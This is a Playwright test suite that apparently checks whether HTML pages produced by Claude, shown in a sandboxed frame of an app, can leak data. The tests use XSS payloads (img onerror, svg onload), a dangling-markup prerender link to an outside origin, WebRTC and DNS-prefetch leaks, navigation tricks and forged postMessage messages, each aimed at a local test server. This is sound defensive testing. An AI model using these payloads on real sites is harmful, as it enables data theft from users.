// Copyright Offene Werkstatt Wädenswil
// SPDX-License-Identifier: MIT

// What a page by Claude can't do (ADR-0055), tried on the real page with every
// way out we know. Each run has a control without our frames: an attempt that
// doesn't work there either would prove nothing.
//
// A browser of its own, because Playwright's usual one hides a gap: it never
// follows connection hints, as an ordinary profile does.

import { mkdtemp, readFile, rm } from "node:fs/promises"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { chromium, expect, test, type BrowserContext, type Locator, type Page } from "@playwright/test"
import { APP_ORIGIN, clearMcp, getAdminFirestore, innerFrame, signInWithGoogle } from "./helpers"
import { ADMIN_EMAIL } from "./global-setup"
import {
  hintAttempts,
  LEAK_DOMAIN,
  navigationAttempt,
  NAVIGATIONS,
  Outside,
  PRERENDER_WAYS,
  prerenderAttempt,
  REQUEST_CHANNELS,
  requestAttempts,
  WEBRTC,
} from "./escape-attempts"
import { connectedToken, savePage } from "./mcp-tool"

const outside = new Outside()
let token: string

test.describe("A page by Claude can't get anything out", () => {
  let context: BrowserContext
  let page: Page
  let profile: string

  /** A signed-in browser; `netLog` notes every address it asks for. */
  async function open(netLog?: string) {
    profile = await mkdtemp(join(tmpdir(), "oww-mcp-sandbox-"))
    context = await chromium.launchPersistentContext(profile, {
      channel: "chromium",
      baseURL: APP_ORIGIN,
      args: netLog ? [`--log-net-log=${netLog}`] : [],
    })
    page = await context.newPage()
    await page.addInitScript(() =>
      addEventListener("message", ({ data }) => {
        if (data === "ran") document.documentElement.dataset.ran = ""
      }),
    )
    await page.goto("/")
    await signInWithGoogle(page, ADMIN_EMAIL)
    await expect(page.getByRole("heading", { name: "Verbundene Apps" })).toBeVisible()
  }
  const close = async () => {
    await context.close()
    await rm(profile, { recursive: true, force: true })
  }

  test.beforeAll(async () => {
    await clearMcp()
    token = await connectedToken()
    await outside.start(Object.keys(WEBRTC).length)
    await open()
  })
  test.afterAll(async () => {
    await close()
    await outside.stop()
    await clearMcp()
  })

  // Nothing says that a request will *not* come, so give it time.
  const settle = (on: Page) => on.waitForTimeout(1500)

  /** The same HTML in a plain frame of somebody else's page. */
  async function control(html: string, on: BrowserContext = context) {
    outside.reset()
    outside.pages.set("/page", html).set("/page-around", '<iframe src="/page"></iframe>')
    const other = await on.newPage()
    await other.goto(`${outside.origin}/page-around`)
    await settle(other)
    for (const tab of on.pages()) if (tab !== page) await tab.close()
    const own = /^(page|favicon)/
    return { hits: outside.hits.filter((hit) => !own.test(hit)), udp: [...outside.udpHits] }
  }

  async function real(html: string, data: object = {}, on: Page = page) {
    outside.reset()
    // Shows that the page's scripts did run, also when the browser has put its
    // "blocked" page in their place since.
    const ran = '<script>top.postMessage("ran", "*")</script>'
    const { link } = await savePage(token, { html: ran + html, data })
    await on.goto(link)
    await expect.poll(() => on.evaluate(() => "ran" in document.documentElement.dataset)).toBe(true)
    await settle(on)
    expect(on.url(), "still our page").toBe(link)
    expect(on.context().pages().filter((tab) => tab.url() !== "about:blank")).toHaveLength(1)
    return { hits: [...outside.hits], udp: [...outside.udpHits] }
  }

  test("by any request", async () => {
    const html = requestAttempts(outside)
    expect([...new Set((await control(html)).hits)].sort()).toEqual(REQUEST_CHANNELS.toSorted())
    expect((await real(html)).hits).toEqual([])
    // Tried, and not merely never reached.
    await expect(innerFrame(page).locator("body[data-done]")).toHaveCount(1)
  })

  test("by a hint to prerender a page", async () => {
    test.setTimeout(120_000)
    const open: string[] = []
    for (const way of PRERENDER_WAYS) {
      // Each its own address: it doesn't ask for the same one again so soon.
      const { hits } = await control(prerenderAttempt(outside, way, `control-${way}`))
      expect(hits).toContain(`control-${way}`)
      if ((await real(prerenderAttempt(outside, way, way))).hits.length > 0) open.push(way)
    }
    expect(open).toEqual([])
  })

  for (const channel of Object.keys(NAVIGATIONS)) {
    test(`by leaving the page: ${channel}`, async () => {
      const html = navigationAttempt(outside, channel)
      expect((await control(html)).hits).toContain(channel)
      expect((await real(html)).hits).toEqual([])
    })
  }

  // Real clicks: a modifier or the middle button opens a new tab, which
  // neither the policy nor the sandbox has a say in.
  const CLICKS: Record<string, Parameters<Locator["click"]>[0]> = {
    middle: { button: "middle" },
    Ctrl: { modifiers: ["Control"] },
    Shift: { modifiers: ["Shift"] },
    "Ctrl+Shift": { modifiers: ["Control", "Shift"] },
    Alt: { modifiers: ["Alt"] },
    left: {},
  }
  // By one name each, as the frame's page may not be read again after a click.
  const LINKS: Record<string, (url: string) => string> = {
    markup: (u) => `<a href="${u}"><b>x</b></a>`,
    svg: (u) => `<svg width="50" height="50"><a href="${u}"><rect width="50" height="50"/></a></svg>`,
    "animated svg": (u) =>
      `<svg width="50" height="50"><a><set attributeName="href" to="${u}"/><rect width="50" height="50"/></a></svg>`,
    "image map": (u) =>
      `<img usemap="#m" width="50" height="50" src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA="><map name="m"><area href="${u}" coords="0,0,50,50"></map>`,
    "set in a click": (u) =>
      `<a id="l">x</a><script>l.onmousedown=l.onclick=l.onauxclick=()=>{l.href="${u}"}</script>`,
    "in a shadow root": (u) =>
      `<div id="s"></div><script>{const a=document.createElement("a");a.href="${u}";a.textContent="x";s.attachShadow({mode:"closed"}).append(a)}</script>`,
  }

  test("by a link the person clicks, however they click it", async () => {
    test.setTimeout(180_000)
    for (const [link, html] of Object.entries(LINKS)) {
      const target = '<style>#t{display:inline-block;padding:0}</style><span id="t">'
      const markup = target + html(`${outside.origin}/followed`) + "</span>"
      outside.reset()
      outside.pages.set("/page-link", markup)
      const other = await context.newPage()
      await other.goto(`${outside.origin}/page-link`)
      await Promise.all([
        context.waitForEvent("page"),
        other.locator("#t").click({ button: "middle" }),
      ])
      await expect.poll(() => outside.hits, `${link}, without our frames`).toContain("followed")
      for (const tab of context.pages()) if (tab !== page) await tab.close()

      await real(markup)
      for (const [how, options] of Object.entries(CLICKS)) {
        await innerFrame(page).locator("#t").click(options)
        await page.waitForTimeout(300)
        expect(outside.hits, `${link}, ${how}`).toEqual([])
        expect(context.pages().filter((tab) => tab.url() !== "about:blank"), how).toHaveLength(1)
      }
      // Nothing for "open in a new tab" either.
      if (link === "markup") await expect(innerFrame(page).locator("a")).not.toHaveAttribute("href")
    }
  })

  test("but a link within the page still works", async () => {
    await real('<a href="#end">x</a><div style="height:3000px"></div><p id="end">Ende</p>')
    await expect(innerFrame(page).getByText("Ende")).not.toBeInViewport()
    await innerFrame(page).getByRole("link", { name: "x" }).click()
    await expect(innerFrame(page).getByText("Ende")).toBeInViewport()
  })

  test("by a name that is markup, when Claude's code doesn't escape it", async () => {
    const bruno = getAdminFirestore().doc("users/e2e-dir-bruno")
    const { firstName } = (await bruno.get()).data()!
    const act = "document.body.dataset.hit=1"
    try {
      for (const hostile of [
        `<img src=x onerror="${act}">`,
        `<svg onload="${act}"></svg>`,
        `<details open ontoggle="${act}">x</details>`,
        `<iframe srcdoc="<script>parent.postMessage(1,'*')</script>"></iframe>`,
        // Would carry off whatever stands in the page up to the next quote.
        `<link rel=prerender href='${outside.origin}/carried?`,
      ]) {
        await bruno.update({ firstName: hostile })
        const render = `<ul id="out"></ul><p>'></p><script>
          const { columns, rows } = oww.data.overdue
          const person = columns.findIndex((c) => c.name === "userId")
          out.innerHTML = rows.map((r) => "<li>" + r[person]?.label + "'></li>").join("")
          out.insertAdjacentHTML("beforeend", rows.map((r) => "<li>" + r[person]?.label + "'></li>").join(""))
          document.body.dataset.done = 1
        </script>`
        const { hits } = await real(render, { overdue: { collection: "overdue_bills" } })
        expect(hits, hostile).toEqual([])
        const claude = innerFrame(page)
        await expect(claude.locator("body[data-done]"), "it did render").toHaveCount(1)
        await expect(claude.locator("li").first()).toBeAttached()
        await expect(claude.locator("[data-hit]"), hostile).toHaveCount(0)
        await expect(claude.locator("iframe, link")).toHaveCount(0)
      }
    } finally {
      await bruno.update({ firstName })
    }
  })

  test("by reading the app around it, or keeping something for later", async () => {
    const attempts: Record<string, string> = {
      "document of the shell": "parent.document.body.innerHTML",
      "document of the app": "top.document.body.innerHTML",
      "address of the app": "top.location.href",
      "storage of the app": "top.localStorage.length",
      "own element": "window.frameElement.tagName",
      cookies: "document.cookie='a=1'",
      localStorage: "localStorage.setItem('a','1')",
      sessionStorage: "sessionStorage.setItem('a','1')",
      indexedDB: "indexedDB.open('a')",
      caches: "caches.open('a').then(()=>report('open'))",
      "a frame inside": "document.body.append(document.createElement('iframe')),window[0].document",
    }
    const entries = Object.entries(attempts)
    await real(
      `<ul id="out"></ul><script>${entries
        .map(
          ([name, code]) =>
            `{const li=document.createElement("li");out.append(li);const report=(r)=>{li.textContent=${JSON.stringify(name)}+": "+r};` +
            `try{const r=(${code});if(r instanceof Promise)r.catch(()=>report("blocked"));else report("open")}catch{report("blocked")}}`,
        )
        .join("\n")}</script>`,
    )
    expect(await innerFrame(page).locator("li").allInnerTexts()).toEqual(
      entries.map(([name]) => `${name}: blocked`),
    )
  })

  test("by a forged message", async () => {
    // `bill` is a real handle and `name` a real name, as Claude's code has them.
    await real(
      `<script>
        const { columns, rows } = oww.data.overdue
        const cell = (name) => rows[0][columns.findIndex((c) => c.name === name)]
        const bill = cell("id").handle, name = cell("userId").label
        const forged = [
          [name], [bill, name], [bill + name], [{ handle: bill, name }], [[bill]], name, { 0: bill, length: 1 },
          Array(501).fill(bill), ["x".repeat(5e6)], [null], [1],
        ].map((handles) => ({ type: "oww:select", handles }))
        forged.push(name, null, [bill], { type: "oww:select" }, { type: "other", handles: [bill] },
          { type: "oww:select", handles: [bill], note: name })
        for (const message of forged) for (const target of [top, parent]) target.postMessage(message, "*")
        // The shell must not take a document from here either.
        parent.postMessage("<h1>swapped</h1>", "*")
        const done = document.createElement("p")
        done.textContent = "sent " + forged.length + (name ? " with a name" : "")
        const ok = document.createElement("button")
        ok.textContent = "ok"
        ok.onclick = () => oww.select([bill, bill])
        document.body.append(done, ok)
      </script>`,
      { overdue: { collection: "overdue_bills" } },
    )
    await expect(innerFrame(page).getByText("sent 17 with a name")).toBeVisible()
    const main = page.getByRole("main")
    await expect(main.getByText("Auswahl ungültig")).toBeVisible()
    await expect(main.getByRole("button", { name: "An Claude übergeben" })).toBeDisabled()

    // An honest one still passes, once per record.
    await innerFrame(page).getByRole("button", { name: "ok" }).click()
    await expect(main.getByText("1 ausgewählt")).toBeVisible()

    // The same from another window is not Claude's page.
    await page.evaluate(() => window.postMessage({ type: "oww:select", handles: [] }, "*"))
    await expect(main.getByText("1 ausgewählt")).toBeVisible()
  })

  // Neither the policy nor the sandbox has a word for these two. Our runtime
  // makes them hard; that it stops every way we know doesn't mean there is no
  // other (ADR-0055).

  test("over WebRTC", async () => {
    test.setTimeout(180_000)
    const open: string[] = []
    for (const [i, [way, html]] of Object.entries(WEBRTC).entries()) {
      // Its own number only: the page before may still be trying.
      expect((await control(html(outside.udpPorts[i]))).udp, way).toContain(i)
      if ((await real(html(outside.udpPorts[i]))).udp.includes(i)) open.push(way)
    }
    expect(open).toEqual([])
  })

  test("by a host name in a connection hint", async () => {
    await close()
    const log = join(await mkdtemp(join(tmpdir(), "oww-mcp-netlog-")), "net.json")
    await open(log)
    await control(hintAttempts(`control.${LEAK_DOMAIN}`))
    await real(hintAttempts(`real.${LEAK_DOMAIN}`))
    await expect(innerFrame(page).locator("body[data-done]")).toHaveCount(1)
    // The log is complete once the browser is closed.
    await context.close()
    const asked = (await readFile(log, "utf8")).match(
      new RegExp(`[\\w-]+\\.\\w+\\.${LEAK_DOMAIN}`, "g"),
    )
    await rm(log)
    expect([...new Set(asked)].sort()).toEqual(
      ["dns-prefetch", "markup", "preconnect"].map((n) => `${n}.control.${LEAK_DOMAIN}`),
    )
  })
})
